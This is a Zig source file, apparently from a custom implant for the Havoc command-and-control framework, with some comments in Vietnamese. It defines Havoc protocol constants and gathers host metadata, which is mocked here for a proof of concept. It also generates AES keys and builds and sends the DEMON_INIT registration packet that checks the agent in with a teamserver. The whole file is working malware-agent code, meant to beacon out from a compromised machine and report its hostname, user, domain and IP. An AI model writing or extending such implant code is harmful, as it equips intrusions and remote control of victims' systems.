const std = @import("std");
const common = @import("../common.zig");
const resolver = @import("../api/resolver.zig");
const defs = @import("../definitions/definitions.zig");
const client = @import("client.zig");
const dbg = common.dbg;

// ===================================================================
// Havoc Protocol Constants (Customized)
// ===================================================================
pub const HAVOC_MAGIC: u32 = 0x5A6B7C8D;
pub const DEMON_INIT: u32 = 99;
pub const COMMAND_CHECKIN: u32 = 100;

pub const HAVOC_HEADER = extern struct {
    magic: u32 = HAVOC_MAGIC,
    agent_id: u32,
    command_id: u32,
    request_id: u32,
    size: u32,
};

// ===================================================================
// Metadata Gathering (Simplified for PoC)
// ===================================================================
pub const AgentMetadata = struct {
    aes_key: [32]u8,
    aes_iv: [16]u8,
    agent_id: u32,
    hostname: []const u8,
    username: []const u8,
    domain: []const u8,
    internal_ip: []const u8,
    process_name: []const u16,
    pid: u32,
    os_version: [5]u32, // Major, Minor, Build, SP, Type
};

pub fn getAgentMetadata() !AgentMetadata {
    // 1. Generate Randoms
    const system_time_ptr = @as(*const [2]u32, @ptrFromInt(0x7FFE0008));
    const seed = @as(u64, system_time_ptr[0]) ^ (@as(u64, system_time_ptr[1]) << 32);
    var prng = std.Random.DefaultPrng.init(seed);
    const random = prng.random();

    var aes_key: [32]u8 = undefined;
    var aes_iv: [16]u8 = undefined;
    random.bytes(&aes_key);
    random.bytes(&aes_iv);
    const agent_id = random.int(u32);

    // 2. Mock System Info (Trong thực tế sẽ dùng GetComputerNameW, GetUserNameW)
    return AgentMetadata{
        .aes_key = aes_key,
        .aes_iv = aes_iv,
        .agent_id = agent_id,
        .hostname = "ZIG-STATION",
        .username = "ADMIN",
        .domain = "WORKGROUP",
        .internal_ip = "192.168.1.50",
        .process_name = &[_]u16{ 'a', 'g', 'e', 'n', 't', '.', 'e', 'x', 'e', 0 },
        .pid = 1234,
        .os_version = .{ 10, 0, 19045, 0, 1 }, // Win 10 22H2
    };
}

// ===================================================================
// Havoc Communication
// ===================================================================
pub fn registerAgent(allocator: std.mem.Allocator) !void {
    dbg("Registering Agent with Havoc Teamserver...", .{});

    const meta = try getAgentMetadata();

    // Xây dựng Payload Metadata theo chuẩn Havoc Demon
    var payload = std.ArrayList(u8).empty;
    defer payload.deinit(allocator);

    // Havoc Register Order:
    // AES Key(32), AES IV(16), Magic(4), DemonID(4), Hostname(Str), Username(String), ...
    try payload.appendSlice(allocator, &meta.aes_key);
    try payload.appendSlice(allocator, &meta.aes_iv);
    
    // Ghi các trường kiểu int
    var buf4: [4]u8 = undefined;
    std.mem.writeInt(u32, &buf4, HAVOC_MAGIC, .little);
    try payload.appendSlice(allocator, &buf4);
    
    std.mem.writeInt(u32, &buf4, meta.agent_id, .little);
    try payload.appendSlice(allocator, &buf4);

    // Ghi String (Havoc String: [Size(4)][Data(N)])
    try appendHavocString(allocator, &payload, meta.hostname);
    try appendHavocString(allocator, &payload, meta.username);
    try appendHavocString(allocator, &payload, meta.domain);
    try appendHavocString(allocator, &payload, meta.internal_ip);

    // Đóng gói Header
    const header = HAVOC_HEADER{
        .agent_id = meta.agent_id,
        .command_id = DEMON_INIT,
        .request_id = 0x8888,
        .size = @as(u32, @intCast(payload.items.len)),
    };

    var final_packet = std.ArrayList(u8).empty;
    defer final_packet.deinit(allocator);
    try final_packet.appendSlice(allocator, std.mem.asBytes(&header));
    try final_packet.appendSlice(allocator, payload.items);

    dbg("Registration packet ready ({d} bytes). Sending...", .{final_packet.items.len});

    // Thực hiện gửi POST request
    const response = try client.sendHavocRequest(allocator, final_packet.items);
    if (response) |res| {
        dbg("Havoc Registration Successful! Server returned {d} bytes.", .{res.len});
        allocator.free(res);
    } else {
        dbg("Havoc Registration Failed (No response).", .{});
    }
}

fn appendHavocString(allocator: std.mem.Allocator, list: *std.ArrayList(u8), str: []const u8) !void {
    var len_buf: [4]u8 = undefined;
    std.mem.writeInt(u32, &len_buf, @as(u32, @intCast(str.len + 1)), .little); // +1 cho null term
    try list.appendSlice(allocator, &len_buf);
    try list.appendSlice(allocator, str);
    try list.append(allocator, 0);
}
